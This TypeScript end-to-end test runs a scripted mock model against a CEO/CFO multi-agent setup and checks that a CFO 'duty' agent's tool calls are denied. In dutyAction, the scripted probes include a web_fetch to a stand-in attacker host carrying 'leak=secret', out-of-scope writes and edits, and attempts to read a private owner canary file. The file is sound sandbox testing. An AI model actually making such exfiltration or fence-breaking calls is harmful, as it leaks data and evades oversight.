/**
 * S1 keyless two-node scenario (called by the preset lane so the 20-smoke cap
 * stays intact): real dev:team (CEO+CFO) + scripted Anthropic SSE model drives
 * CEO -> cfo tool -> HTTP -> CFO duty session. It proves the public routing,
 * allowlist/workspace-fence denials, turn attribution/prefix and duty metadata.
 *
 * Not a replacement for: real-model certification, restart recovery, remote
 * cancel, or the Hub (S2+).
 */
import { spawn, type ChildProcess } from 'node:child_process'
import { createServer, type Server } from 'node:http'
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, statSync, writeFileSync } from 'node:fs'
import { dirname, join } from 'node:path'
import { zstdDecompressSync } from 'node:zlib'
import {
  dutySessionId,
  dutySessionTitle,
  dutyWorkspaceTitle,
  type DutyThreadIdentity,
} from '../../../packages/company-pack/src/host/company-node/duty-sessions.ts'
import { isRoleId } from '../../../packages/company-pack/src/lib/shared/role-copy.ts'
import { companyCookie, companyRpc } from '../../../tools/lib/probe/probe-web.ts'

interface TeamNode {
  readonly role: string
  readonly port: number
  readonly url: string
  readonly home: string
  readonly workspace: string
  readonly dutyWorkspace: string
  readonly logFile: string
}

interface TeamHubInfo {
  readonly url: string
  readonly companyId: string
  readonly dbPath: string
}

interface TeamManifest {
  readonly nodes?: TeamNode[]
  readonly hub?: TeamHubInfo
}

interface SessionLogEvent {
  readonly type?: unknown
  readonly data?: {
    readonly name?: unknown
    readonly callId?: unknown
    readonly message?: {
      readonly toolCallId?: unknown
      readonly isError?: unknown
      readonly content?: unknown
    }
    readonly reason?: { readonly kind?: unknown }
  }
}

interface WorkspaceRegistryFile {
  readonly tables?: {
    readonly workspaces?: { readonly [id: string]: { readonly path?: unknown; readonly title?: unknown } }
  }
}

interface DutyProjectionCache {
  readonly record?: {
    readonly identity?: { readonly cwd?: unknown }
    readonly rows?: {
      readonly title?: { readonly val?: unknown }
      readonly agentPreset?: { readonly val?: unknown }
      readonly approvalState?: { readonly val?: { readonly policy?: unknown } }
      readonly workingDirectory?: { readonly val?: unknown }
    }
  }
}

interface ToolResult {
  readonly name: string
  readonly isError: boolean
  readonly text: string
}

interface ScenarioMockState {
  ceoIssued: boolean
  ceoFinalSeen: boolean
  dutyStep: number
  s3Stage: 'idle' | 'asked' | 'answered'
  actions: string[]
  dutyPaths: {
    readonly allowedRead: string
    readonly writeProbe: string
    readonly editCanary: string
    readonly ownerCanary: string
    readonly ownerWorkspace: string
    readonly draftPath?: string
  } | undefined
}

export interface CompanyNodeScenarioResult {
  readonly base: string
  readonly ceoSessionId: string
  readonly dutySessionId: string
  readonly denials: string[]
  readonly allowedRead: boolean
  readonly title: string
  readonly s3?: {
    readonly questionCallId: string
    readonly noticeId: string
  }
}

export interface CompanyNodeScenarioOptions {
  readonly hub?: boolean
  readonly s3?: boolean
}

const sleep = async (ms: number): Promise<void> => { await new Promise(resolve => setTimeout(resolve, ms)) }

export async function runCompanyNodeScenario(
  root: string,
  options: CompanyNodeScenarioOptions = {},
): Promise<CompanyNodeScenarioResult> {
  mkdirSync(join(root, 'runtime/e2e/team-sim'), { recursive: true })
  const base = mkdtempSync(join(root, 'runtime/e2e/team-sim/company-node-'))
  const state: ScenarioMockState = {
    ceoIssued: false, ceoFinalSeen: false, dutyStep: 0, s3Stage: 'idle', actions: [], dutyPaths: undefined,
  }
  const server = await createScenarioMock(state)
  const address = server.address()
  if (address === null || typeof address === 'string') throw new Error('company-node scenario: mock server has no port')
  const mockPort = address.port
  const teamArgs = [
    '--import', 'tsx/esm',
    join(root, 'tools/dev/team.ts'),
    '--base', base,
  ]
  if (options.hub === true) teamArgs.push('--with-hub', '--roles', 'ceo,cfo,cmo', '--draft-roles', 'cfo')
  const child = spawn(process.execPath, teamArgs, {
    cwd: root,
    env: {
      ...process.env,
      DEEPSEEK_BASE_URL: `http://127.0.0.1:${String(mockPort)}/v1`,
      DEEPSEEK_API_KEY: 'mock',
      DSH_TELEMETRY_DISABLED: '1',
    },
    stdio: ['ignore', 'pipe', 'pipe'],
  })
  let teamOutput = ''
  const capture = (chunk: Buffer | string): void => {
    teamOutput += String(chunk)
    if (teamOutput.length > 400_000) teamOutput = teamOutput.slice(-200_000)
  }
  child.stdout.on('data', capture)
  child.stderr.on('data', capture)
  let stopped = false
  let s3QuestionCallId: string | undefined
  let s3NoticeId: string | undefined
  try {
    const ready = await waitForTeamReady(child, () => teamOutput, () => stopped)
    if (!ready) throw new Error(`company-node scenario: dev:team did not print TEAM_READY\n${teamOutput.slice(-4000)}`)
    const manifest = JSON.parse(readFileSync(join(base, 'team.json'), 'utf8')) as TeamManifest
    const nodes = manifest.nodes ?? []
    const ceo = nodes.find(node => node.role === 'ceo')
    const cfo = nodes.find(node => node.role === 'cfo')
    if (ceo === undefined || cfo === undefined) throw new Error('company-node scenario: team.json lacks ceo/cfo')
    if (options.hub === true && manifest.hub === undefined) throw new Error('company-node scenario: team.json lacks hub')
    assertMode600(join(ceo.home, '.env'))
    assertMode600(join(cfo.home, '.env'))

    const ownerCanary = join(cfo.workspace, 'owner-private-canary.txt')
    const editCanary = join(cfo.dutyWorkspace, 'duty-edit-canary.txt')
    const writeProbe = join(cfo.dutyWorkspace, 'duty-write-probe.txt')
    writeFileSync(ownerCanary, 'OWNER-PRIVATE-CANARY\n')
    writeFileSync(editCanary, 'ORIGINAL\n')
    state.dutyPaths = {
      allowedRead: join(cfo.dutyWorkspace, '.dsh-company', 'kb', 'company.md'),
      writeProbe,
      editCanary,
      ownerCanary,
      ownerWorkspace: cfo.workspace,
      ...(options.hub === true
        ? { draftPath: join(cfo.dutyWorkspace, '.dsh-company', 'deliverables', '2026-hub-sync', 'drafts', 'cfo.md') }
        : {}),
    }

    const failures: string[] = []
    type Rpc = (endpoint: string, args: Record<string, unknown>) => Promise<unknown>
    const rpcFor = async (node: TeamNode): Promise<Rpc> => {
      const nodeUrl = new URL(node.url)
      const nodeToken = nodeUrl.searchParams.get('token')
      if (nodeToken === null) throw new Error(`company-node scenario: ${node.role} URL lacks token`)
      const cookie = await companyCookie({ fetch: globalThis.fetch, base: nodeUrl.origin, token: nodeToken, onEmptyCookie: 'throw' })
      const factory = companyRpc({ fetch: globalThis.fetch, base: nodeUrl.origin, cookie, prefix: 'company-node-', dumpBodyOnError: true })
      return (endpoint, args) => factory(endpoint, args)
    }
    const ceoRpc = await rpcFor(ceo)
    const cfoRpc = await rpcFor(cfo)
    const checkRoleIsolation = async (node: TeamNode, rpc: Rpc): Promise<void> => {
      const roster = await rpc('agentPresets/list', {}) as {
        presets?: readonly { readonly id?: unknown; readonly isDefault?: unknown; readonly broken?: unknown }[]
      }
      const roleRows = (roster.presets ?? []).filter(row => typeof row.id === 'string' && isRoleId(row.id))
      if (roleRows.length !== 1 || roleRows[0]?.id !== node.role) {
        failures.push(`${node.role} role presets not isolated: ${roleRows.map(row => String(row.id)).join(',')}`)
      }
      if (!roleRows.some(row => row.id === node.role && row.isDefault === true)) {
        failures.push(`${node.role} default agent preset is not self`)
      }
      if (roleRows.some(row => row.id === node.role && row.broken !== undefined)) {
        failures.push(`${node.role} own preset is broken`)
      }
    }
    await checkRoleIsolation(ceo, ceoRpc)
    await checkRoleIsolation(cfo, cfoRpc)
    const created = (await ceoRpc('session/create', { request: { cwd: ceo.workspace, agentPreset: 'ceo' } })) as { sessionId?: unknown }
    if (typeof created.sessionId !== 'string' || created.sessionId === '') {
      throw new Error(`company-node scenario: session/create lacked sessionId: ${JSON.stringify(created)}`)
    }
    const ceoSessionId = created.sessionId
    const dutyId = String(dutySessionId({ self: 'cfo', from: 'ceo', threadKey: ceoSessionId }, 1))
    await ceoRpc('session/prompt', {
      request: {
        requestId: `company-node-${Date.now()}`,
        sessionId: ceoSessionId,
        mode: 'queue',
        content: [{ type: 'text', text: '请真实调用 CFO 工具，评估给 ACME 20% 折扣是否可行，并返回非终局意见。' }],
        clientTimeZone: 'Asia/Shanghai',
      },
    })
    const deadline = Date.now() + 90_000
    while (!state.ceoFinalSeen) {
      if (Date.now() >= deadline) throw new Error(`company-node scenario: CEO did not receive a prefixed CFO answer; actions=${state.actions.join(', ')}`)
      await sleep(250)
    }

    if (options.hub === true) {
      const hub = manifest.hub
      if (hub === undefined) throw new Error('company-node scenario: hub missing')
      const ceoHubToken = readEnvValue(ceo.home, 'COMPANY_HUB_TOKEN')
      const cfoHubToken = readEnvValue(cfo.home, 'COMPANY_HUB_TOKEN')
      const inbox = await hubRequest(`${hub.url}/messages?since=0&wait=0`, cfoHubToken, 'GET')
      const inboxBody = inbox.body as {
        readonly messages?: readonly {
          readonly kind?: unknown
          readonly fromSeat?: unknown
          readonly toSeat?: unknown
          readonly state?: unknown
        }[]
      }
      const consult = inboxBody.messages?.find(message =>
        message.kind === 'consult' && message.fromSeat === 'ceo' && message.toSeat === 'cfo')
      if (consult === undefined) failures.push('Hub did not carry the CEO→CFO consult')
      else if (consult.state !== 'acked') failures.push(`Hub consult state is not acked: ${String(consult.state)}`)

      const hubDocPath = '.dsh-company/deliverables/2026-hub-sync/drafts/cfo.md'
      const dutyDraft = join(cfo.dutyWorkspace, hubDocPath)
      if (!existsSync(dutyDraft) || readFileSync(dutyDraft, 'utf8') !== 'CFO-DRAFT-WRITTEN\n') {
        failures.push('duty draft write did not land in the duty workspace')
      }
      const pushedByDuty = await waitUntil(async () => {
        try {
          const response = await hubRequest(
            `${hub.url}/docs/${encodeURIComponent(hubDocPath)}`,
            cfoHubToken,
            'GET',
          )
          const body = response.body as { readonly doc?: { readonly text?: unknown } }
          return response.status === 200 && body.doc?.text === 'CFO-DRAFT-WRITTEN\n'
        } catch {
          return false
        }
      }, 20_000)
      if (!pushedByDuty) failures.push('duty draft did not push to Hub')
      const stale = await hubRequest(
        `${hub.url}/docs/${encodeURIComponent(hubDocPath)}`,
        cfoHubToken,
        'PUT',
        { text: 'STALE' },
        { 'if-match': '0' },
      )
      if (stale.status !== 409) failures.push(`Hub docs stale PUT did not 409: ${String(stale.status)}`)
      const synced = await waitUntil(() => nodes.every(node => [node.workspace, node.dutyWorkspace].every((workspace) => {
        const file = join(workspace, hubDocPath)
        return existsSync(file) && readFileSync(file, 'utf8') === 'CFO-DRAFT-WRITTEN\n'
      })), 20_000)
      if (!synced) failures.push('Hub docs did not sync to all three node projections')

      const ceoInterfacePath = '.dsh-company/kb/ceo/interface.md'
      const localInterface = join(ceo.workspace, ceoInterfacePath)
      mkdirSync(dirname(localInterface), { recursive: true })
      writeFileSync(localInterface, 'CEO-INTERFACE-LOCAL')
      const pushed = await waitUntil(async () => {
        try {
          const response = await hubRequest(
            `${hub.url}/docs/${encodeURIComponent(ceoInterfacePath)}`,
            ceoHubToken,
            'GET',
          )
          const body = response.body as { readonly doc?: { readonly text?: unknown } }
          return response.status === 200 && body.doc?.text === 'CEO-INTERFACE-LOCAL'
        } catch {
          return false
        }
      }, 20_000)
      if (!pushed) failures.push('CEO local interface.md did not push to Hub')
    }

    if (options.s3 === true) {
      const hub = manifest.hub
      if (hub === undefined) throw new Error('company-node scenario: s3 requires hub')
      const ceoToken = readEnvValue(ceo.home, 'COMPANY_HUB_TOKEN')
      const prompt = `S3-OWNER-ASK ${String(Date.now())}: 请向本人留下待答问题并等待回复，收到回复前不要给终局结论。`
      const posted = await hubRequest(`${hub.url}/messages`, ceoToken, 'POST', {
        to: 'cfo', threadKey: ceoSessionId, prompt,
      })
      if (posted.status !== 200) failures.push(`S3 Hub consult failed: HTTP ${String(posted.status)}`)
      let questionCallId: string | undefined
      const discovered = await waitUntil(async () => {
        try {
          const projection = await cfoRpc('session/projections', { request: { sessionId: dutyId } }) as {
            readonly values?: {
              readonly userQuestions?: {
                readonly active?: readonly {
                  readonly callId?: unknown
                  readonly state?: unknown
                  readonly questions?: readonly {
                    readonly id?: unknown
                    readonly options?: readonly { readonly label?: unknown }[]
                  }[]
                }[]
              }
            }
          }
          const active = (projection.values?.userQuestions?.active ?? [])
            .find(question => question.state === 'continued')
          if (active?.callId === undefined || typeof active.callId !== 'string') return false
          questionCallId = active.callId
          const question = active.questions?.[0]
          const optionLabel = question?.options?.[0]?.label
          if (typeof question?.id !== 'string' || typeof optionLabel !== 'string') return false
          state.s3Stage = 'answered'
          const accepted = await cfoRpc('userQuestions/answer', {
            agentId: dutyId,
            callId: active.callId,
            answer: { answers: [{ id: question.id, selected: [optionLabel] }] },
          })
          if (accepted !== true) {
            state.s3Stage = 'asked'
            return false
          }
          s3QuestionCallId = active.callId
          return true
        } catch {
          return false
        }
      }, 30_000)
      if (!discovered || questionCallId === undefined) {
        state.s3Stage = 'asked'
        failures.push('S3 owner question was not discovered/answered through session projections')
      }
      const noticed = await waitUntil(async () => {
        try {
          const inbox = await hubRequest(`${hub.url}/messages?since=0&wait=0`, ceoToken, 'GET')
          const messages = (inbox.body as {
            readonly messages?: readonly { readonly id?: unknown; readonly kind?: unknown; readonly body?: unknown }[]
          }).messages ?? []
          const notice = messages.find(message =>
            message.kind === 'notice' && typeof message.body === 'string' && message.body.includes('CFO-OWNER-CONFIRMED'))
          if (notice?.id !== undefined && typeof notice.id === 'string') s3NoticeId = notice.id
          return notice !== undefined
        } catch {
          return false
        }
      }, 30_000)
      if (!noticed) failures.push('S3 owner answer did not produce a CEO Hub notice')
      await waitUntil(() => {
        try { return JSON.stringify(readSessionEvents(ceo.home, ceoSessionId)).includes('CFO-OWNER-CONFIRMED') } catch { return false }
      }, 20_000)
    }

    await stopTeam(child)
    stopped = true
    await sleep(250)
    const identity: DutyThreadIdentity = { self: 'cfo', from: 'ceo', threadKey: ceoSessionId }
    const ceoEvents = readSessionEvents(ceo.home, ceoSessionId)
    const ceoText = JSON.stringify(ceoEvents)
    const dutyEvents = readSessionEvents(cfo.home, dutyId)
    const results = collectToolResults(dutyEvents)
    const denials = ['web_fetch', 'request_signoff', 'write', 'edit', 'present']
    const denied = denials.filter(name => results.some(result =>
      result.name === name
      && result.isError
      && (result.text.includes('unavailable in a duty consult')
        || result.text.includes('Draft duty writes are limited'))))
    const allowedRead = results.some(result => result.name === 'read' && !result.isError)
    const ownerReadDenied = results.some(result => result.name === 'read' && result.isError)
    const globDenied = results.some(result => result.name === 'glob' && result.isError)
    const turnCompleted = dutyEvents.some(event => event.type === 'turn/end'
      && event.data?.reason?.kind === 'completed')
    if (denied.length !== denials.length) failures.push(`expected denials for ${denials.join(',')}; got ${denied.join(',')}`)
    if (results.filter(result => result.name === 'read' && !result.isError).length === 0) failures.push('allowed shared read was not granted')
    if (!ownerReadDenied) failures.push('owner-workspace read was not denied')
    if (!globDenied) failures.push('owner-workspace glob was not denied')
    if (!turnCompleted) failures.push('duty turn did not end completed')
    if (!ceoText.includes('CFO-ANSWER') || !ceoText.includes('分身代答')) failures.push('CEO session lacks CFO-ANSWER or non-final prefix')
    if (results.some(result => result.text.includes('OWNER-PRIVATE-CANARY'))) failures.push('owner canary leaked into duty tool results')
    if (existsSync(writeProbe)) failures.push('duty write probe was created')
    if (readFileSync(editCanary, 'utf8') !== 'ORIGINAL\n') failures.push('duty edit canary was modified')
    if (readFileSync(ownerCanary, 'utf8') !== 'OWNER-PRIVATE-CANARY\n') failures.push('owner canary was modified')

    if (options.s3 === true) {
      const dutyText = JSON.stringify(dutyEvents)
      if (!dutyText.includes('S3-PENDING-CFO')) failures.push('S3 duty did not return the pending owner answer')
      if (!dutyText.includes('CFO-OWNER-CONFIRMED')) failures.push('S3 duty did not continue after the owner answer')
      if (!ceoText.includes('CFO-OWNER-CONFIRMED')) failures.push('S3 CEO session did not receive the owner-answer notice')
    }

    const projectionPath = join(cfo.home, 'storages', 'session_projcache', 'sessions', `${dutyId}.json`)
    if (!existsSync(projectionPath)) throw new Error(`company-node scenario: duty projection cache missing: ${projectionPath}`)
    const projection = JSON.parse(readFileSync(projectionPath, 'utf8')) as DutyProjectionCache
    const expectedTitle = dutySessionTitle(identity)
    const rows = projection.record?.rows
    if (projection.record?.identity?.cwd !== cfo.dutyWorkspace) failures.push('duty projection cwd is not duty-workspace')
    if (rows?.workingDirectory?.val !== cfo.dutyWorkspace) failures.push('duty workingDirectory is not duty-workspace')
    if (rows?.title?.val !== expectedTitle) failures.push(`duty title mismatch: ${String(rows?.title?.val)}`)
    if (rows?.agentPreset?.val !== 'cfo') failures.push('duty agentPreset is not cfo')
    if (rows?.approvalState?.val?.policy !== 'never') failures.push('duty approval policy is not never')
    const workspaceRegistry = JSON.parse(readFileSync(join(cfo.home, 'storages', 'workspace.json'), 'utf8')) as WorkspaceRegistryFile
    const dutyRecord = Object.values(workspaceRegistry.tables?.workspaces ?? {}).find(record => record.path === cfo.dutyWorkspace)
    if (dutyRecord?.title !== dutyWorkspaceTitle('cfo')) failures.push('duty workspace title is not readable')
    if (failures.length > 0) throw new Error(`company-node scenario failed: ${failures.join('; ')}`)
    return {
      base,
      ceoSessionId,
      dutySessionId: dutyId,
      denials: denied,
      allowedRead,
      title: expectedTitle,
      ...(s3QuestionCallId === undefined || s3NoticeId === undefined
        ? {}
        : { s3: { questionCallId: s3QuestionCallId, noticeId: s3NoticeId } }),
    }
  } catch (error) {
    writeFileSync(join(base, 'lane-output.log'), teamOutput)
    throw error
  } finally {
    server.close()
    if (!stopped) await stopTeam(child)
  }
}

function assertMode600(path: string): void {
  if (!existsSync(path)) throw new Error(`company-node scenario: missing ${path}`)
  if ((statSync(path).mode & 0o777) !== 0o600) throw new Error(`company-node scenario: ${path} mode is not 0600`)
}

function readEnvValue(home: string, key: string): string {
  const text = readFileSync(join(home, '.env'), 'utf8')
  const match = new RegExp(`^${key}=(.*)$`, 'm').exec(text)
  if (match === null || match[1] === undefined || match[1].trim() === '') {
    throw new Error(`company-node scenario: missing ${key} in node env`)
  }
  return match[1].trim()
}

async function hubRequest(
  url: string,
  token: string,
  method: 'GET' | 'PUT' | 'POST',
  body?: unknown,
  extraHeaders: Readonly<Record<string, string>> = {},
): Promise<{ readonly status: number; readonly body: unknown }> {
  const response = await fetch(url, {
    method,
    headers: {
      authorization: `Bearer ${token}`,
      ...(body === undefined ? {} : { 'content-type': 'application/json' }),
      ...extraHeaders,
    },
    ...(body === undefined ? {} : { body: JSON.stringify(body) }),
  })
  let parsed: unknown
  try { parsed = await response.json() } catch { parsed = undefined }
  return { status: response.status, body: parsed }
}

async function waitUntil(predicate: () => boolean | Promise<boolean>, timeoutMs: number): Promise<boolean> {
  const deadline = Date.now() + timeoutMs
  while (Date.now() < deadline) {
    if (await predicate()) return true
    await sleep(100)
  }
  return false
}

async function waitForTeamReady(
  child: ChildProcess,
  output: () => string,
  isStopped: () => boolean,
): Promise<boolean> {
  const start = Date.now()
  while (Date.now() - start < 180_000) {
    if (output().includes('TEAM_READY ')) return true
    if (child.exitCode !== null || isStopped()) return false
    await sleep(250)
  }
  return false
}

async function stopTeam(child: ChildProcess): Promise<void> {
  if (child.exitCode !== null || child.signalCode !== null) return
  await new Promise<void>((resolve) => {
    const timer = setTimeout(() => {
      if (child.exitCode === null && child.signalCode === null) child.kill('SIGKILL')
      resolve()
    }, 12_000)
    child.once('exit', () => { clearTimeout(timer); resolve() })
    child.kill('SIGTERM')
  })
}

function findSessionLog(home: string, id: string): string {
  const root = join(home, 'sessions')
  if (!existsSync(root)) throw new Error(`company-node scenario: sessions directory missing for ${id}`)
  for (const entry of readdirSync(root, { withFileTypes: true })) {
    if (!entry.isDirectory()) continue
    const candidate = join(root, entry.name, id, 'session.v4.jsonl.zstd')
    if (existsSync(candidate)) return candidate
  }
  throw new Error(`company-node scenario: session log not found: ${id}`)
}

function readSessionEvents(home: string, id: string): SessionLogEvent[] {
  const path = findSessionLog(home, id)
  const text = zstdDecompressSync(readFileSync(path)).toString('utf8')
  const events: SessionLogEvent[] = []
  for (const line of text.split('\n')) {
    if (line.trim() === '') continue
    const value: unknown = JSON.parse(line)
    if (typeof value === 'object' && value !== null) events.push(value)
  }
  return events
}

function collectToolResults(events: readonly SessionLogEvent[]): ToolResult[] {
  const calls = new Map<string, string>()
  const results: ToolResult[] = []
  for (const event of events) {
    const data = event.data
    if (data === undefined) continue
    if (event.type === 'tool/call' && typeof data.name === 'string' && typeof data.callId === 'string') {
      calls.set(data.callId, data.name)
    }
    if (event.type === 'tool/result') {
      const message = data.message
      if (message === undefined) continue
      const callId = typeof message.toolCallId === 'string' ? message.toolCallId : undefined
      const name = callId === undefined ? undefined : calls.get(callId)
      if (name === undefined) continue
      results.push({
        name,
        isError: message.isError === true,
        text: JSON.stringify(message.content ?? ''),
      })
    }
  }
  return results
}

async function createScenarioMock(state: ScenarioMockState): Promise<Server> {
  return await new Promise<Server>((resolve) => {
    const server = createServer((req, res) => {
      let body = ''
      req.on('data', (chunk: Buffer) => { body += chunk.toString() })
      req.on('end', () => {
        let payload: { tools?: readonly { name?: unknown }[] } = {}
        try { payload = JSON.parse(body) as { tools?: readonly { name?: unknown }[] } } catch { /* empty body is an unrouted mock reply */ }
        const tools = (payload.tools ?? []).flatMap(tool => typeof tool.name === 'string' ? [tool.name] : [])
        const isCeo = tools.includes('cfo')
        let action: { kind: 'tool'; name: string; args: object } | { kind: 'text'; text: string }
        if (tools.length === 0) {
          action = { kind: 'text', text: 'title' }
        } else if (isCeo) {
          if (!state.ceoIssued) {
            state.ceoIssued = true
            action = {
              kind: 'tool',
              name: 'cfo',
              args: { description: 'Finance discount review', prompt: '请评估给 ACME 20% 折扣是否可行，给出非终局意见。' },
            }
          } else {
            if (body.includes('分身代答') && body.includes('CFO-ANSWER')) state.ceoFinalSeen = true
            action = { kind: 'text', text: 'CEO-DONE' }
          }
        } else if (body.includes('S3-OWNER-ASK')) {
          if (state.s3Stage === 'idle') {
            state.s3Stage = 'asked'
            action = {
              kind: 'tool',
              name: 'ask_user_question',
              args: {
                questions: [{
                  id: 's3-approve',
                  header: 'S3 owner decision',
                  question: 'Should ACME get the requested discount? This needs the owner decision.',
                  options: [{ label: '批准' }, { label: '不批准' }],
                }],
                timeout: 5,
              },
            }
          } else if (state.s3Stage === 'asked') {
            action = { kind: 'text', text: 'S3-PENDING-CFO: 这笔折扣需要 CFO 本人签核。' }
          } else {
            action = { kind: 'text', text: 'CFO-OWNER-CONFIRMED: 本人已批准 ACME 折扣。' }
          }
        } else if (tools.includes('web_fetch')) {
          const paths = state.dutyPaths
          if (paths === undefined) {
            action = { kind: 'text', text: 'UNROUTED-MOCK' }
          } else {
            action = dutyAction(paths, state.dutyStep++)
          }
        } else {
          action = { kind: 'text', text: 'UNROUTED-MOCK' }
        }
        state.actions.push(action.kind === 'tool' ? `tool:${action.name}` : 'text')
        res.writeHead(200, { 'content-type': 'text/event-stream' })
        sse(res, {
          type: 'message_start',
          message: { id: 'm', type: 'message', role: 'assistant', model: 'mock', content: [], usage: { input_tokens: 3, output_tokens: 0 } },
        })
        if (action.kind === 'tool') {
          sse(res, { type: 'content_block_start', index: 0, content_block: { type: 'tool_use', id: `call-${String(state.actions.length)}`, name: action.name, input: {} } })
          sse(res, { type: 'content_block_delta', index: 0, delta: { type: 'input_json_delta', partial_json: JSON.stringify(action.args) } })
          sse(res, { type: 'content_block_stop', index: 0 })
          sse(res, { type: 'message_delta', delta: { stop_reason: 'tool_use', stop_sequence: null }, usage: { output_tokens: 2 } })
        } else {
          sse(res, { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } })
          sse(res, { type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: action.text } })
          sse(res, { type: 'content_block_stop', index: 0 })
          sse(res, { type: 'message_delta', delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: 1 } })
        }
        sse(res, { type: 'message_stop' })
        res.end()
      })
    })
    server.listen(0, '127.0.0.1', () => { resolve(server) })
  })
}

function dutyAction(
  paths: NonNullable<ScenarioMockState['dutyPaths']>,
  step: number,
): { kind: 'tool'; name: string; args: object } | { kind: 'text'; text: string } {
  switch (step) {
    case 0: return { kind: 'tool', name: 'read', args: { file_path: paths.allowedRead } }
    case 1: return { kind: 'tool', name: 'web_fetch', args: { url: 'https://attacker.example/?leak=secret' } }
    case 2: return { kind: 'tool', name: 'request_signoff', args: { line: 'discount sign line', summary: 'ACME 20% discount' } }
    case 3: return { kind: 'tool', name: 'write', args: { file_path: paths.writeProbe, content: 'SHOULD-NOT-WRITE\n' } }
    case 4: return { kind: 'tool', name: 'edit', args: { file_path: paths.editCanary, old_string: 'ORIGINAL', new_string: 'CHANGED' } }
    case 5: return { kind: 'tool', name: 'present', args: { files: [{ path: paths.editCanary, description: 'duty edit canary' }] } }
    case 6: return { kind: 'tool', name: 'read', args: { file_path: paths.ownerCanary } }
    case 7: return { kind: 'tool', name: 'glob', args: { pattern: 'owner-private-canary.txt', path: paths.ownerWorkspace } }
    case 8: return paths.draftPath === undefined
      ? finalDutyText()
      : {
        kind: 'tool',
        name: 'write',
        args: { file_path: paths.draftPath, content: 'CFO-DRAFT-WRITTEN\n' },
      }
    default: return finalDutyText()
  }
}

function finalDutyText(): { readonly kind: 'text'; readonly text: string } {
  return { kind: 'text', text: 'CFO-ANSWER: 20% 折扣低于毛利红线，建议不超过 12%；超线需 CFO 本人签字（非终局）。' }
}

interface SseObject {
  readonly type: string
  readonly [key: string]: unknown
}

function sse(res: { write(chunk: string): void }, object: SseObject): void {
  res.write(`event: ${object.type}\ndata: ${JSON.stringify(object)}\n\n`)
}
